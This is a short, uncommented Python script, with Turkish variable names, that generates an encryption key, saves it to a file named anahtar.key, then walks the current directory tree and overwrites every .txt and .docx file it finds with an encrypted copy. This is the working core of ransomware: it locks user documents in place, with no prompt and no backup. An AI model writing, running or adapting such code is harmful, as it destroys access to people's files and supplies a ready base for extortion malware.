import os
from cryptography.fernet import Fernet
k=Fernet.generate_key()
open("anahtar.key","wb").write(k)
f=Fernet(k)
for r,_,ds in os.walk("."):
    for d in ds:
        if d.endswith((".txt",".docx")):
            y=os.path.join(r,d)
            v=open(y,"rb").read()
            open(y,"wb").write(f.encrypt(v))
